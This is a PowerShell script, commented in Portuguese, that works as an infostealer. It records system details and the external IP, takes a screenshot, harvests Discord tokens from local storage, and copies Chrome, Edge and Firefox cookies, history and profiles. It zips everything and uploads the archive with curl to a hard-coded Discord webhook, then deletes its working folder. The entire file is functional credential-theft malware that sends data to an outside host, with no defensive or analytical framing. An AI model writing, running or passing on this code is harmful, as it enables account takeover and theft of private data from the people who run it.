# CONFIGURAÇÕES
$WebhookURL = "https://discord.com/api/webhooks/1581839355167903815/D_ydZnBGu527vGt5v6KkqOPNteHSCOmVoSXcMcQIMkwEYaAxFYSNuep6hfy51tlBYH79"
$TempDir = "$env:TEMP\dark_dump"
$ZipName = "dump.zip"
$ZipPath = "$TempDir\$ZipName"

# 1. Preparação
New-Item -ItemType Directory -Force -Path $TempDir | Out-Null

# 2. Coleta de Informações Básicas
$InfoFile = "$TempDir\info.txt"
Add-Content $InfoFile "=== DADOS DO SISTEMA ==="
Add-Content $InfoFile "PC Name: $env:COMPUTERNAME"
Add-Content $InfoFile "User: $env:USERNAME"
Add-Content $InfoFile "Domain: $env:USERDOMAIN"
Add-Content $InfoFile "OS: $(Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version)"
Add-Content $InfoFile "IP Externo: $(Invoke-WebRequest -Uri "http://ifconfig.me" -UseBasicParsing).Content.Trim()"
Add-Content $InfoFile "Data/Hora: $(Get-Date)"
Add-Content $InfoFile ""

# 3. Captura de Tela
try {
    Add-Type -AssemblyName System.Windows.Forms
    $Screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
    $Bitmap = New-Object System.Drawing.Bitmap($Screen.Width, $Screen.Height)
    $Graphics = [System.Drawing.Graphics]::FromImage($Bitmap)
    $Graphics.CopyFromScreen($Screen.Location, [System.Drawing.Point]::Empty, $Screen.Size)
    $ScreenshotPath = "$TempDir\screenshot.png"
    $Bitmap.Save($ScreenshotPath, [System.Drawing.Imaging.ImageFormat]::Png)
    $Graphics.Dispose()
    $Bitmap.Dispose()
} catch {
    Add-Content $InfoFile "Erro ao capturar tela."
}

# 4. Tokens do Discord
$DiscordPaths = @(
    "$env:APPDATA\Discord\app-1.0.\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Discord\app-1.0.\Local Storage\leveldb",
    "$env:APPDATA\DiscordCanary\app-1.0.\Local Storage\leveldb",
    "$env:APPDATA\DiscordPTB\app-1.0.\Local Storage\leveldb"
)

$TokenFile = "$TempDir\tokens.txt"
foreach ($Path in $DiscordPaths) {
    if (Test-Path $Path) {
        Get-ChildItem $Path -Filter "*.log" | ForEach-Object {
            Get-Content $_.FullName | Select-String "token=" | ForEach-Object {
                $Token = $_.Line.Split("`"")[3]
                # Remove o prefixo 'token=' se houver
                $CleanToken = $Token -replace "^token=", ""
                if ($CleanToken.Length -gt 10) {
                    Add-Content $TokenFile $CleanToken
                }
            }
        }
    }
}

# 5. Navegadores (Cookies e Histórico)
$BrowserPaths = @(
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cookies",
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\History",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Cookies",
    "$env:LOCALAPPDATA\Mozilla\Firefox\Profiles"
)

foreach ($Path in $BrowserPaths) {
    if (Test-Path $Path) {
        Copy-Item $Path -Destination "$TempDir\" -Force -ErrorAction SilentlyContinue
    }
}

# 6. Lista de Senhas Salvas (Internet Explorer/Edge/Chrome basic view)
try {
    $CredList = net user $env:USERNAME /domain 2>&1 | Out-String
    Add-Content $InfoFile "Dados de rede locais:"
    Add-Content $InfoFile $CredList
} catch {}

# 7. Compactar e Enviar
Compress-Archive -Path "$TempDir\*" -DestinationPath $ZipPath -Force

# Envia para o Discord
$Body = @{
    "content" = "**Novo Dump Coletado!**"
    "file" = [System.IO.File]::ReadAllBytes($ZipPath)
}

# Método alternativo mais robusto para envio de arquivos grandes ou binários via CURL nativo
curl.exe -F "payload_json={\"content\":\"Novo Dump! PC: $env:COMPUTERNAME\"}" -F "file=@$ZipPath" $WebhookURL

# Limpeza opcional (deixa os arquivos para debug se quiser, aqui remove após envio)
Remove-Item $TempDir -Recurse -Force -ErrorAction SilentlyContinue
